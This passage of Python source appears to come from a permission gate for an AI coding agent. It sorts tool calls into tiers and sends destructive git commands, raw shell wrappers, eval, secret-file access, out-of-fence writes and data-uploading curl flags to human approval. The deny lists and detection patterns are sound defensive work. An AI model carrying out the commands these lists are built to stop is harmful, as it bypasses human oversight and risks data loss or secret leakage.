        data["audit"] = data["audit"][-MAX_PROJECT_PERMISSION_AUDIT:]
        _atomic_write_json(path, data)

    return {"ok": True, "revoked": _project_permission_rule_record(removed), "permissions": data}


def _normalize_project_audit_entry(entry) -> dict:
    src = entry if isinstance(entry, dict) else {}
    return {
        "id": str(src.get("id") or ("paud_" + uuid.uuid4().hex[:8])),
        "ts": str(src.get("ts") or _now_iso()),
        "tier": str(src.get("tier") or ""),
        "decision": str(src.get("decision") or ""),
        "tool_name": str(src.get("tool_name") or ""),
        "target_summary": str(src.get("target_summary") or "")[:200],
        "matched_preset": str(src.get("matched_preset") or ""),
        "matched_rule_id": str(src.get("matched_rule_id") or ""),
        "session_key": str(src.get("session_key") or ""),
        "actor_thread_id": str(src.get("actor_thread_id") or ""),
        "actor_tier": str(src.get("actor_tier") or ""),
        "actor_handle": str(src.get("actor_handle") or "").strip().lower(),
        "rule_id": str(src.get("rule_id") or ""),
        "rule": str(src.get("rule") or ""),
        "reason": str(src.get("reason") or src.get("detail") or "")[:300],
        "detail": str(src.get("detail") or src.get("reason") or "")[:300],
    }


def record_project_permission_audit(project_id, entry, *, projects_dir=None, max_entries=500) -> dict:
    """Append one normalized audit entry to a project's store (retaining the last ``max_entries``)."""
    path = project_permissions_path(project_id, projects_dir=projects_dir)
    pid = str(project_id or "").strip()
    try:
        limit = max(1, int(max_entries))
    except (TypeError, ValueError):
        limit = MAX_PROJECT_PERMISSION_AUDIT
    rec = _normalize_project_audit_entry(entry)
    with _PERMISSIONS_LOCK:
        data = _load_project_permissions_unlocked(path, pid)
        data["audit"].append(rec)
        data["audit"] = data["audit"][-limit:]
        _atomic_write_json(path, data)
    return rec


_SHELL_COMMAND_KEYS = ("command", "CommandLine", "cmd", "script", "command_line")
_PATH_INPUT_KEYS = (
    "file_path", "path", "Path", "TargetFile", "AbsolutePath", "SearchPath",
    "directory", "notebook_path", "target_path", "output_path",
)


def _extract_shell_command(tool_input) -> str:
    if isinstance(tool_input, dict):
        for key in _SHELL_COMMAND_KEYS:
            val = tool_input.get(key)
            if isinstance(val, str) and val.strip():
                return val.strip()
    elif isinstance(tool_input, str):
        return tool_input.strip()
    return ""


def _extract_primary_path(tool_input) -> str:
    if isinstance(tool_input, dict):
        for key in _PATH_INPUT_KEYS:
            val = tool_input.get(key)
            if isinstance(val, str) and val.strip():
                return val.strip()
    elif isinstance(tool_input, str):
        return tool_input.strip()
    return ""


def _is_shell_tool(tool_name) -> bool:
    return str(tool_name or "").strip().lower() in _SHELL_TOOLS


def _canonical_tool(tool_name) -> str:
    low = str(tool_name or "").strip().lower()
    if low in _FILE_TOOL_CANONICAL:
        return _FILE_TOOL_CANONICAL[low]
    if low in _WRITE_FILE_TOOLS:
        return "Write"
    if low in _READ_FILE_TOOLS:
        return "Read"
    if low in _SHELL_TOOLS:
        return "Bash" if low != "powershell" else "PowerShell"
    return str(tool_name or "").strip()


_SUBSTITUTION_RE = re.compile(r"\$\(([^()]*)\)|`([^`]*)`")


def _extract_substitution_contents(command: str) -> list[str]:
    """Return the raw inner text of every ``$(...)`` / backtick substitution, outermost first."""
    out = []
    for match in _SUBSTITUTION_RE.finditer(str(command or "")):
        inner = match.group(1) or match.group(2) or ""
        inner = inner.strip()
        if inner:
            out.append(inner)
    return out


def _shell_redirect_targets(command: str) -> list[str]:
    targets = []
    for match in _SHELL_WRITE_REDIRECT_RE.finditer(command or ""):
        targets.append(match.group("path"))
    for match in _SHELL_WRITE_CMDLET_RE.finditer(command or ""):
        targets.append(match.group("path"))
    out = []
    for raw in targets:
        cleaned = raw.strip().strip("\"'")
        if not cleaned:
            continue
        if cleaned.replace("\\", "/").lower() in ("/dev/null", "nul", "/dev/stdout", "/dev/stderr"):
            continue
        out.append(cleaned)
    return out


def _tier3_shell_escalation_reasons(
    command: str,
    *,
    project=None,
    cwd=None,
    blocked_path="",
    caller_role=None,
    self_init=False,
    projects_dir=None,
) -> list[str]:
    reasons = []
    cmd = str(command or "").strip()
    if not cmd:
        return reasons

    # 0. Malformed / obfuscated shell commands are always Tier 3.
    obfuscated = _is_shell_command_unparseable_or_obfuscated(cmd)
    if obfuscated:
        reasons.append(obfuscated)

    # 1. Evaluate every chain segment -- including segments recursively extracted from command
    #    substitutions -- for destructive / raw-shell / find / python -c / rg-grep ignore bypass /
    #    admin.py / ops-cloud / doctl / gh / git guardrails / :4100 non-GET / write-fence checks.
    parsed_segments = []
    for segment in _all_tier3_shell_segments(cmd):
        reasons.extend(
            _eval_segment_shell_reasons(
                segment,
                project=project,
                cwd=cwd,
                caller_role=caller_role,
                self_init=self_init,
                projects_dir=projects_dir,
            )
        )
        cleaned_seg = _BENIGN_REDIRECT_RE.sub(" ", segment).strip()
        if not cleaned_seg:
            continue
        try:
            raw_tokens = [t.strip("\"'") for t in shlex.split(cleaned_seg, posix=(os.name != "nt")) if t.strip("\"'")]
        except ValueError:
            raw_tokens = [t.strip("\"'") for t in cleaned_seg.split() if t.strip("\"'")]
        if not raw_tokens:
            continue
        exe_stem, eff_tokens = _unwrap_wrapper_tokens(raw_tokens)
        parsed_segments.append((segment, exe_stem, eff_tokens))

    # 2. Force-push / hard reset / forced clean (whole-command sweep, including wrapped chains).
    low = cmd.lower()
    if re.search(r"\bgit\s+push\b[^\n]*?(?:--force-with-lease|--force|(?:^|\s)-f(?:\s|$))", low):
        reasons.append("git push --force requires human approval")
    if re.search(r"\bgit\s+reset\s+--hard\b", low):
        reasons.append("git reset --hard requires human approval")
    if re.search(r"\bgit\s+clean\b[^\n]*?(?:-\w*f|--force)", low):
        reasons.append("git clean -f requires human approval")

    # 3. Cloud / production / billing / account mutations, per segment so a single
    #    allow-listed `gh pr merge --match-head-commit <sha>` under the `app-ops`
    #    preset does not blanket-exempt the rest of the chain.
    ops_merge_ok = _project_has_preset(project, "app-ops")
    for segment, exe_stem, eff_tokens in parsed_segments:
        if not any(pattern.search(segment) for pattern in _CLOUD_MUTATION_PATTERNS):
            continue
        if exe_stem == "gh" and ops_merge_ok and _is_safe_gh_pr_merge_segment(eff_tokens):
            continue
        reasons.append("cloud or production mutation requires human approval")
        break

    # 4. Raw shells, command substitution, eval/iex.
    if _RAW_SHELL_WRAPPER_RE.search(cmd):
        reasons.append("raw shell wrapper (bash -c / sh -c / powershell -c / cmd /c) requires human approval")
    if _EVAL_TOKENS_RE.search(cmd):
        reasons.append("eval/iex execution requires human approval")
    if _SHELL_SUBSTITUTION_RE.search(cmd):
        for inner in _extract_substitution_contents(cmd):
            for segment in _split_tier3_shell_segments(inner):
                cleaned_inner = _BENIGN_REDIRECT_RE.sub(" ", segment).strip()
                try:
                    itoks = [t.strip("\"'") for t in shlex.split(cleaned_inner, posix=(os.name != "nt")) if t.strip("\"'")]
                except ValueError:
                    itoks = [t.strip("\"'") for t in cleaned_inner.split() if t.strip("\"'")]
                if not itoks:
                    continue
                exe_stem, _ = _unwrap_wrapper_tokens(itoks)
                if exe_stem in _DESTRUCTIVE_CHAIN_EXES or exe_stem in _RAW_SHELL_EXES:
                    reasons.append("command substitution running destructive commands requires human approval")
                    break
            else:
                continue
            break

    # 5. Output redirection or shell file mutation (cp/mv/touch/sed -i/tar -C/rsync/Tee-Object) outside the project write fence.
    if project is not None:
        for target in _shell_file_mutation_targets(cmd):
            if not evaluate_project_path_fence(project, target, is_write=True, cwd=cwd)["allowed"]:
                reasons.append(f"shell write outside the project fence ('{target}') requires human approval")
                break

    # 6. Explicit blocked_path / decision_reason carrying an out-of-fence write.
    for extra in (blocked_path,):
        text = str(extra or "").strip()
        if not text or project is None:
            continue
        if evaluate_project_path_fence(project, text, is_write=True, cwd=cwd)["allowed"]:
            continue
        reasons.append(f"target '{text}' is outside the project write fence")
        break

    # Deduplicate while preserving order.
    out = []
    for reason in reasons:
        if reason not in out:
            out.append(reason)
    return out


def is_tier3_escalation(
    tool_name,
    tool_input,
    *,
    project=None,
    cwd=None,
    blocked_path="",
    decision_reason="",
    is_safety_check=False,
    protected_blocked=False,
    caller_role=None,
    self_init=False,
    projects_dir=None,
) -> list[str]:
    """Return human-readable Tier 3 reasons; an empty list means the request is not Tier 3."""
    reasons = []
    raw_tool = str(tool_name or "").strip()
    low_tool = raw_tool.lower()

    # wp-h9q.7: untracked headless subagent tools are always Tier 3 (Standing Rule #8)
    # in both Gate 0 modes.
    if low_tool in _UNTRACKED_SUBAGENT_TOOLS:
        reasons.append(
            f"untracked headless subagent tool '{raw_tool}' requires human approval (Standing Rule #8)"
        )

    nested = []
    if isinstance(tool_input, dict) and low_tool in _WRITE_FILE_TOOLS:
        _collect_write_tool_path_strings(tool_input, nested, low_tool=low_tool)
    elif isinstance(tool_input, (dict, list, tuple, set)):
        _collect_nested_strings(tool_input, nested)
    elif isinstance(tool_input, str) and tool_input.strip():
        nested = [tool_input.strip()]

    # (a) Protected secrets, anywhere.
    if protected_blocked:
        reasons.append("protected secret target requires human approval")
    else:
        for text in [blocked_path, decision_reason, _extract_primary_path(tool_input)] + nested:
            if isinstance(text, str) and is_protected_secret_target(text):
                reasons.append("protected secret target requires human approval")
                break

    # (b) Safety-check escalations are always human-only.
    if is_safety_check:
        reasons.append("safety-check escalation requires human approval")

    # (c) Writes outside the project write fence -- every target path of a write tool,
    #     including MultiEdit ``edits`` entries and ``paths`` / ``files`` / ``targets`` lists.
    if project is not None and low_tool in _WRITE_FILE_TOOLS:
        write_targets: list[str] = []
        primary = _extract_primary_path(tool_input) or str(blocked_path or "").strip()
        if primary:
            write_targets.append(primary)
        if isinstance(tool_input, dict):
            for key in ("edits", "paths", "files", "targets"):
                val = tool_input.get(key)
                items = val if isinstance(val, (list, tuple)) else ([val] if isinstance(val, str) else [])
                for item in items:
                    if isinstance(item, str) and item.strip():
                        write_targets.append(item.strip())
                    elif isinstance(item, dict):
                        for sub_key in ("file_path", "path", "notebook_path", "target_path"):
                            sub = item.get(sub_key)
                            if isinstance(sub, str) and sub.strip():
                                write_targets.append(sub.strip())
                                break
        checked_targets: list[str] = []
        for target in write_targets:
            if target in checked_targets:
                continue
            checked_targets.append(target)
            fence = evaluate_project_path_fence(project, target, is_write=True, cwd=cwd)
            if not fence["allowed"]:
                reasons.append(f"write outside the project fence ('{target}') requires human approval")
                break

    # (c2) Grep-family tools that bypass ignore rules or scan hidden / ignored files.
    if low_tool in ("grep", "grep_search") and isinstance(tool_input, dict):
        grep_bypass = any(bool(tool_input.get(key)) for key in ("no_ignore", "hidden", "unrestricted"))
        if not grep_bypass:
            for key in ("flags", "args", "extra_args"):
                val = tool_input.get(key)
                items = val if isinstance(val, (list, tuple)) else ([val] if isinstance(val, str) else [])
                for item in items:
                    if isinstance(item, str) and _is_rg_grep_ignore_bypass("grep", ["grep"] + item.split()):
                        grep_bypass = True
                        break
                if grep_bypass:
                    break
        if grep_bypass:
            reasons.append("search that ignores ignore rules (rg/grep bypass) requires human approval")

    # (d) Shell tools with destructive / external-impact commands.
    if low_tool in _SHELL_TOOLS or (not raw_tool and isinstance(tool_input, dict) and _extract_shell_command(tool_input)):
        command = _extract_shell_command(tool_input)
        reasons.extend(
            _tier3_shell_escalation_reasons(
                command,
                project=project,
                cwd=cwd,
                caller_role=caller_role,
                self_init=self_init,
                projects_dir=projects_dir,
            )
        )

    # Shell redirection in a non-shell tool_input is still an external-impact write.
    if project is not None and low_tool not in _SHELL_TOOLS:
        for text in nested:
            if not isinstance(text, str) or not text.strip():
                continue
            if _SHELL_WRITE_REDIRECT_RE.search(text):
                reasons.extend(
                    _tier3_shell_escalation_reasons(
                        text,
                        project=project,
                        cwd=cwd,
                        caller_role=caller_role,
                        self_init=self_init,
                        projects_dir=projects_dir,
                    )
                )
                break

    out = []
    for reason in reasons:
        if reason and reason not in out:
            out.append(reason)
    return out


def _iter_effective_segments(parsed_segments):
    """Yield ``(index, parsed)`` skipping ``cd``/``pushd`` preludes that precede another segment."""
    for idx, parsed in enumerate(parsed_segments):
        if parsed[1] in _CHAIN_PRELUDE_EXES and idx + 1 < len(parsed_segments):
            continue
        yield idx, parsed


def _parse_preset_segments(command: str, *, posix_mode: bool = True):
    segments = _split_shell_chain(str(command or ""))
    if not segments:
        return None
    out = []
    for segment in segments:
        parsed = _parse_shell_segment(segment, posix_mode=posix_mode)
        if parsed is None:
            return None
        out.append(parsed)
    return out


def _shell_prelude_ok(parsed_segments, project, cwd) -> bool:
    """Every ``cd``/``pushd`` prelude must target an existing in-fence directory."""
    for idx, (_exe_base, exe_stem, tokens) in enumerate(parsed_segments):
        if idx + 1 >= len(parsed_segments) or exe_stem not in _CHAIN_PRELUDE_EXES:
            continue
        target = str(tokens[1]).strip() if len(tokens) > 1 else ""
        if not target:
            return False
        if not evaluate_project_path_fence(project, target, is_write=True, cwd=cwd)["allowed"]:
            return False
    return True


_GIT_WORKTREE_ADD_VALUE_FLAGS = frozenset({"-b", "-B", "--orphan", "--reason"})


def _git_worktree_add_path(args: list[str]) -> str:
    """Extract the target directory path of ``git worktree add``, skipping option values."""
    toks = [str(t).strip() for t in (args or []) if str(t).strip()]
    idx = 0
    while idx < len(toks):
        tok = toks[idx]
        low = tok.lower()
        if tok == "--":
            idx += 1
            return toks[idx] if idx < len(toks) else ""
        if tok in ("-b", "-B") or low in ("--orphan", "--reason"):
            idx += 2
            continue
        if low.startswith(("--orphan=", "--reason=")) or (
            len(tok) > 2 and tok[:2] in ("-b", "-B")
        ):
            idx += 1
            continue
        if tok.startswith("-"):
            idx += 1
            continue
        return tok
    return ""


def _preset_match_git_readonly(parsed_segments, *, project=None, cwd=None) -> bool:
    """Match strictly read-only git inspection subcommands (no add/commit/fetch/tag/worktree add)."""
    effective = [p for _i, p in _iter_effective_segments(parsed_segments)]
    if not effective:
        return False
    for _exe_base, exe_stem, tokens in effective:
        if exe_stem != "git":
            return False
        if _ops_git_has_unsafe_global_flags(tokens):
            return False
        sub, sub_args, global_dirs = _parse_git_subcommand(tokens)
        if not sub or sub in _GIT_DANGEROUS_SUBCOMMANDS:
            return False
        if project is not None:
            for gdir in global_dirs:
                if not evaluate_project_path_fence(project, gdir, is_write=False, cwd=cwd)["allowed"]:
                    return False
        joined_args = " ".join(str(t) for t in sub_args)
        if _GIT_DANGEROUS_FLAGS_RE.search(joined_args):
            return False
        for raw_arg in sub_args:
            arg_str = str(raw_arg).strip()
            low_arg = arg_str.lower()
            if low_arg in _OPS_GIT_FORBIDDEN_SUB_FLAGS or any(
                low_arg.startswith(f + "=") for f in _OPS_GIT_FORBIDDEN_SUB_FLAGS
            ):
                return False
            # Reject file-writing or external-program flags on read-only git subcommands
            # (e.g. `git diff --output=...`, `git log -o ...`, `git show --ext-diff`,
            # `git grep -O ...`, `git grep --open-files-in-pager=...`).
            if (
                low_arg in ("--output", "-o", "--ext-diff", "--textconv", "--open-files-in-pager")
                or arg_str == "-O"
                or low_arg.startswith("--output=")
                or low_arg.startswith("--open-files-in-pager=")
                or (arg_str.startswith("-o") and len(arg_str) > 2)
                or (arg_str.startswith("-O") and len(arg_str) > 2)
            ):
                return False
        if sub in _GIT_READONLY_SUBCOMMANDS:
            continue
        if sub == "branch":
            for arg in sub_args:
                low_a = str(arg).strip().lower()
                if not low_a:
                    continue
                if low_a in _GIT_READONLY_BRANCH_FLAGS or low_a.startswith("--format="):
                    continue
                return False
            continue
        if sub == "stash":
            if len(sub_args) == 1 and str(sub_args[0]).strip().lower() == "list":
                continue
            return False
        if sub == "worktree":
            if len(sub_args) == 1 and str(sub_args[0]).strip().lower() == "list":
                continue
            return False
        if sub == "tag":
            if len(sub_args) == 1 and str(sub_args[0]).strip().lower() in ("-l", "--list"):
                continue
            return False
        return False
    return True


def _preset_match_git_local(parsed_segments, *, project=None, cwd=None) -> bool:
    effective = [p for _i, p in _iter_effective_segments(parsed_segments)]
    if not effective:
        return False
    for _exe_base, exe_stem, tokens in effective:
        if exe_stem != "git":
            return False
        sub = str(tokens[1]).strip().lower() if len(tokens) > 1 else ""
        if not sub or sub in _GIT_DANGEROUS_SUBCOMMANDS or sub not in _GIT_SAFE_SUBCOMMANDS:
            return False
        if sub == "stash" and (len(tokens) < 3 or str(tokens[2]).strip().lower() != "list"):
            return False
        if sub == "worktree":
            wt_action = str(tokens[2]).strip().lower() if len(tokens) > 2 else ""
            if wt_action == "list":
                pass
            elif wt_action == "add":
                wt_path = _git_worktree_add_path(tokens[3:])
                if not wt_path or project is None:
                    return False
                if not evaluate_project_path_fence(project, wt_path, is_write=True, cwd=cwd)["allowed"]:
                    return False
            else:
                return False
        if _GIT_DANGEROUS_FLAGS_RE.search(" ".join(str(t) for t in tokens[1:])):
            return False
        for raw_arg in tokens[2:]:
            low_arg = str(raw_arg).strip().lower()
            if low_arg in _OPS_GIT_FORBIDDEN_SUB_FLAGS or any(
                low_arg.startswith(f + "=") for f in _OPS_GIT_FORBIDDEN_SUB_FLAGS
            ):
                return False
    return True


_SOURCE_INDEX_SAFE_FLAGS = frozenset({
    "--lang", "--section", "--filter", "--max-lines", "--json", "-h", "--help",
})


def _preset_script_tokens_safe(tokens, *, project=None, cwd=None, allowed_flags=None) -> bool:
    """Secret-scan every token of a bounded script invocation and fence every
    non-flag token inside the project read fence (wp-8zf.1). Fails closed when
    ``project`` is ``None``."""
    if project is None:
        return False
    for raw in tokens:
        text = str(raw).strip().strip("\"'")
        if not text:
            continue
        if is_protected_secret_target(text):
            return False
        if text.startswith("-"):
            flag_name, sep, flag_val = text.partition("=")
            if allowed_flags is not None and flag_name.lower() not in allowed_flags:
                return False
            if sep and flag_val and is_protected_secret_target(flag_val.strip("\"'")):
                return False
            continue
        if not evaluate_project_path_fence(project, text, is_write=False, cwd=cwd)["allowed"]:
            return False
    return True


def _canonical_source_index_script() -> pathlib.Path:
    """The installed wolfepack repo's own ``scripts/source-index.py``, resolved.

    Exact mirror of :func:`_cp_expected_set_preview_script` for the portable
    cross-project indexer (wp-4y0.46): ``permissions.py`` lives at
    ``<repo>/packages/wolfeden/permissions.py``, so the repo root is
    ``parents[2]``. Gate 0 compares an invoked script against this exact
    resolved path; any other look-alike ``.../scripts/source-index.py``
    (another checkout, a planted copy) fails closed.
    """
    return (pathlib.Path(__file__).resolve().parents[2] / "scripts" / "source-index.py").resolve()


def _source_index_script_token_is_canonical(script) -> bool:
    """True when ``script`` resolves exactly to the canonical indexer path.

    Hardened like the control-plane helper scripts (wp-4y0.23 / wp-m2a.5):
    no ``..`` segments, no control characters, exact resolved-path equality.
    """
    text = str(script or "").strip().strip("\"'").replace("\\", "/")
    if not text or ".." in text:
        return False
    if any(ord(ch) <= 32 or ord(ch) == 127 for ch in text):
        return False
    try:
        resolved = pathlib.Path(text).resolve()
    except (OSError, ValueError):
        return False
    return resolved == _canonical_source_index_script()


def _is_safe_source_index_call(tokens, *, proj=None, cwd=None) -> bool:
    """True for ``python [-B] <canonical source-index.py> [safe flags] <target>``.

    The portable cross-project invocation (wp-4y0.46 / brg_441cbfedb4): a Pup
    or Alpha working inside a Halo / my-app / any non-WolfePack fence can
    run the installed wolfepack repo's own read-only indexer on files INSIDE
    its own fence. The script token must resolve exactly to
    :func:`_canonical_source_index_script`; flags are limited to
    :data:`_SOURCE_INDEX_SAFE_FLAGS`; every remaining token is secret-scanned
    and read-fence-checked by :func:`_preset_script_tokens_safe` (which fails
    closed when ``proj`` is ``None``). Look-alike script paths, ``-c``/``-m``
    inline forms and unlisted flags all return False and fall through to the
    caller's generic checks.
    """
    if proj is None:
        return False
    args = [str(t) for t in (tokens or [])[1:]]
    if args and args[0].strip().strip("\"'") == "-B":
        args = args[1:]
    if not args:
        return False
    if not _source_index_script_token_is_canonical(args[0]):
        return False
    return _preset_script_tokens_safe(
        args[1:], project=proj, cwd=cwd, allowed_flags=_SOURCE_INDEX_SAFE_FLAGS
    )


def _preset_tmp_scratch_script(script):
    """Structurally safe ``.wolfepack-tmp/<...>.py`` scratch target (wp-8zf.1).

    Returns the scratch-relative path when ``script`` names a ``.py`` file
    inside ``.wolfepack-tmp/`` (optionally in nested scratch dirs), else
    ``None``. ``..`` segments, empty path parts, absolute paths and non-``.py``
    suffixes are rejected here, before the project fence is consulted, so a
    traversal like ``.wolfepack-tmp/../evil.py`` can never ride the fence's
    lexical resolution (which would place it inside the project root).
    """
    m = re.fullmatch(r"(?:\.[/\\])?\.wolfepack-tmp[/\\](.+)", script, re.IGNORECASE)
    if not m:
        return None
    parts = re.split(r"[/\\]", m.group(1))
    if any(p in ("..", "") for p in parts):
        return None
    if not parts[-1].lower().endswith(".py"):
        return None
    return m.group(1)


def _preset_match_python_dev(parsed_segments, *, project=None, cwd=None) -> bool:
    effective = [p for _i, p in _iter_effective_segments(parsed_segments)]
    if not effective:
        return False
    for _exe_base, exe_stem, tokens in effective:
        if exe_stem in _DIRECT_PYTHON_TOOLS:
            continue
        if exe_stem not in _PYTHON_EXES:
            return False
        args = [str(t).strip() for t in tokens[1:]]
        # One optional leading `-B` (wp-8zf.1). No other flag is accepted:
        # `-c`, `-`, `-e`, `-I`, `-X` and heredoc forms stay outside Tier 1.
        if args and args[0] == "-B":
            args = args[1:]
        if not args:
            return False
        if args[0] == "-m":
            if len(args) >= 2 and args[1] in _PYTHON_MODULES:
                continue
            return False
        script = args[0].strip("\"'")
        if re.fullmatch(r"(?:\.[/\\])?scripts[/\\]check\.py", script, re.IGNORECASE):
            continue
        # wp-8zf.1 bounded verification surface: the repo's source-index
        # inspection script and structurally safe `.wolfepack-tmp/<...>.py`
        # scratch scripts. Every token is secret-scanned and every non-flag
        # argument must resolve inside the project read fence; arbitrary
        # `python foo.py` outside these families stays out.
        if re.fullmatch(r"(?:\.[/\\])?scripts[/\\]source-index\.py", script, re.IGNORECASE):
            if not _preset_script_tokens_safe(
                args[1:], project=project, cwd=cwd, allowed_flags=_SOURCE_INDEX_SAFE_FLAGS
            ):
                return False
            continue
        # wp-4y0.46: the canonical absolute path of the installed repo's own
        # source-index.py — the portable cross-project invocation (a Pup in a
        # Halo / my-app worktree has no relative scripts/source-index.py).
        # Validated exactly like the relative form: safe flags only, every
        # target in-fence, no secrets; look-alikes fail closed.
        if _source_index_script_token_is_canonical(script):
            if not _preset_script_tokens_safe(
                args[1:], project=project, cwd=cwd, allowed_flags=_SOURCE_INDEX_SAFE_FLAGS
            ):
                return False
            continue
        if _preset_tmp_scratch_script(script) is not None:
            if not _preset_script_tokens_safe(args, project=project, cwd=cwd):
                return False
            continue
        return False
    return True


def _preset_match_web_deno_node(parsed_segments, *, project=None, cwd=None) -> bool:
    effective = [p for _i, p in _iter_effective_segments(parsed_segments)]
    if not effective:
        return False
    for _exe_base, exe_stem, tokens in effective:
        sub = str(tokens[1]).strip().lower() if len(tokens) > 1 else ""
        if exe_stem in _DENO_EXES:
            if sub not in _DENO_SUBCOMMANDS:
                return False
            if sub == "fmt" and not any(str(t).strip() == "--check" for t in tokens[2:]):
                return False
        elif exe_stem == "npm":
            if sub == "test":
                continue
            if sub == "run" and len(tokens) >= 3 and str(tokens[2]).strip().lower() == "test":
                continue
            return False
        elif exe_stem == "npx":
            if sub not in _NPX_TEST_EXES:
                return False
        elif exe_stem == "node":
            # wp-8zf.1: syntax-check only. `node --check <file>...` — tokens[1]
            # must be exactly `--check` (never -e/--eval, -p/--print,
            # -r/--require, --import, --loader or any other flag, which execute
            # code), and every remaining token must be a non-flag file target
            # inside the project fence that is not a protected secret.
            if project is None or len(tokens) < 3 or str(tokens[1]).strip() != "--check":
                return False
            for raw in tokens[2:]:
                text = str(raw).strip().strip("\"'")
                if not text or text.startswith("-") or is_protected_secret_target(text):
                    return False
                if not evaluate_project_path_fence(project, text, is_write=False, cwd=cwd)["allowed"]:
                    return False
            continue
        elif exe_stem in _NODE_TEST_EXES:
            continue
        else:
            return False
    return True


def _preset_match_go_dev(parsed_segments, *, project=None, cwd=None) -> bool:
    effective = [p for _i, p in _iter_effective_segments(parsed_segments)]
    if not effective:
        return False
    for _exe_base, exe_stem, tokens in effective:
        if exe_stem != "go":
            return False
        sub = str(tokens[1]).strip().lower() if len(tokens) > 1 else ""
        if sub not in _GO_SUBCOMMANDS:
            return False
    return True


def _preset_match_shell_inspect(parsed_segments, *, project=None, cwd=None) -> bool:
    effective = [p for _i, p in _iter_effective_segments(parsed_segments)]
    if not effective:
        return False
    for _exe_base, exe_stem, tokens in effective:
        if exe_stem not in _INSPECT_EXES:
            return False
        if exe_stem == "find":
            if any(str(t).strip().lower() in _FIND_DANGEROUS_FLAGS for t in tokens[1:]):
                return False
        if project is None:
            continue
        for tok in tokens[1:]:
            text = str(tok).strip().strip("\"'")
            if not text or text.startswith("-"):
                continue
            if not evaluate_project_path_fence(project, text, is_write=False, cwd=cwd)["allowed"]:
                return False
    return True


#: ``git`` subcommands the ``app-ops`` preset may run (still subject to the guards below).
_OPS_GIT_SUBCOMMANDS = frozenset({
    "status", "diff", "log", "branch", "show", "rev-parse", "rev-list", "add", "commit",
    "checkout", "switch", "fetch", "pull", "merge", "rebase", "cherry-pick", "tag",
    "ls-files", "grep", "describe", "check-ignore", "symbolic-ref", "restore", "reset",
    "worktree", "push", "stash", "remote",
})

#: ``git remote`` subcommands that mutate configuration.
_OPS_GIT_REMOTE_MUTATIONS = frozenset({
    "add", "remove", "rm", "set-url", "rename", "prune", "set-head", "set-branches",
})

#: ``git push`` flags that delete or force-update refs.
_OPS_GIT_PUSH_DANGEROUS_FLAGS = frozenset({"-d", "--delete", "--prune", "--tags"})

#: ``curl`` flags that mutate, write files, or load config; never allowed in the ops preset.
_OPS_CURL_FORBIDDEN_SHORT_FLAGS = frozenset({
    "-d", "-F", "-T", "-o", "-O", "-K", "-:", "-D", "-c", "-b",
})
_OPS_CURL_FORBIDDEN_LONG_FLAGS = frozenset({
    "--data", "--data-raw", "--data-binary", "--data-urlencode", "--data-ascii",
    "--json", "--form", "--form-string", "--upload-file",
    "--output", "--remote-name", "--config", "--next",
    "--dump-header", "--cookie-jar", "--cookie",
})

#: Short ``curl`` flags whose letters are safe to cluster (e.g. ``-fsSL``).
_OPS_CURL_SAFE_SHORT_LETTERS = frozenset("sSfLiv")
#: Short ``curl`` flags that take a value (case-sensitive; ``-X`` is handled explicitly).
_OPS_CURL_VALUE_SHORT_FLAGS = frozenset({"-H", "-m", "-A", "-w"})
_OPS_CURL_VALUE_LONG_FLAGS = frozenset({
    "--header", "--max-time", "--connect-timeout", "--user-agent", "--write-out",
    "--retry", "--retry-delay",
})
_OPS_CURL_SAFE_LONG_FLAGS = frozenset({
    "--silent", "--show-error", "--fail", "--location", "--include", "--compressed",
    "--http1.1", "--http2",
})

_OPS_HEALTH_HOST_RE = re.compile(r"^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)+$")


def _resolve_ops_health_hosts(project=None) -> tuple[str, ...]:
    """Return allowed ``/api/version`` health-check hostnames from project config or env.

    Reads ``project.get("ops_health_hosts")`` (list of hostnames) and/or the
    comma-separated ``WOLFEPACK_OPS_HEALTH_HOSTS`` env var. Returns ``()`` when
    neither is configured so no private domains are ever hardcoded.
    """
    candidates: list[str] = []
    if isinstance(project, dict):
        raw_hosts = project.get("ops_health_hosts")
        if isinstance(raw_hosts, (list, tuple, set)):
            candidates.extend(str(h) for h in raw_hosts if h is not None)
        elif isinstance(raw_hosts, str) and raw_hosts.strip():
            candidates.extend(raw_hosts.split(","))
    env_hosts = os.environ.get("WOLFEPACK_OPS_HEALTH_HOSTS", "")
    if env_hosts.strip():
        candidates.extend(env_hosts.split(","))
    cleaned: list[str] = []
    seen: set[str] = set()
    for raw in candidates:
        host = str(raw or "").strip().lower().rstrip(".")
        if not host or host in seen:
            continue
        if _OPS_HEALTH_HOST_RE.fullmatch(host):
            seen.add(host)
            cleaned.append(host)
    return tuple(cleaned)
_OPS_CURL_HOSTS_BETTERSTACK = (
    "uptime.betterstack.com",
    "telemetry.betterstack.com",
    "betteruptime.com",
    "logs.betterstack.com",
)

_OPS_SCRIPT_RE = re.compile(
    r"(?:\.[/\\])?scripts[/\\](?:check|trainmerge|broadcast|opsapi)\.py", re.IGNORECASE
)


def _preset_match_ops_gh(tokens: list[str]) -> bool:
    if len(tokens) < 3 or str(tokens[1]).strip().lower() != "pr":
        return False
    sub = str(tokens[2]).strip().lower()
    if sub in ("checks", "view", "list"):
        return True
    if sub == "merge":
        return _is_safe_gh_pr_merge_segment(tokens)
    return False


_OPS_GIT_SAFE_GLOBAL_BOOL_FLAGS = frozenset({"-p", "--paginate", "--no-pager"})
_OPS_GIT_FORBIDDEN_SUB_FLAGS = frozenset({"--exec", "--upload-pack", "--receive-pack"})


def _ops_git_has_unsafe_global_flags(tokens: list[str]) -> bool:
    """Return True if ``git`` carries global options (like ``-c``, ``--exec-path``, ``--git-dir``)
    that can execute arbitrary code or escape the repository."""
    toks = [str(t) for t in (tokens or [])]
    idx = 1
    while idx < len(toks):
        tok = toks[idx]
        low = tok.lower()
        if not tok.startswith("-"):
            return False
        if tok == "-C":
            idx += 2 if idx + 1 < len(toks) else 1
            continue
        if tok.startswith("-C") and len(tok) > 2:
            idx += 1
            continue
        if low == "--work-tree":
            idx += 2 if idx + 1 < len(toks) else 1
            continue
        if low.startswith("--work-tree="):
            idx += 1
            continue
        if low in _OPS_GIT_SAFE_GLOBAL_BOOL_FLAGS:
            idx += 1
            continue
        # Reject -c, --exec-path, --git-dir, --namespace, --config-env, and any unknown global flag.
        return True
    return False


def _preset_match_ops_git(tokens: list[str], *, project, cwd) -> bool:
    if _ops_git_has_unsafe_global_flags(tokens):
        return False
    sub, sub_args, global_dirs = _parse_git_subcommand(tokens)
    if not sub or sub not in _OPS_GIT_SUBCOMMANDS:
        return False
    if project is None:
        return False
    for gdir in global_dirs:
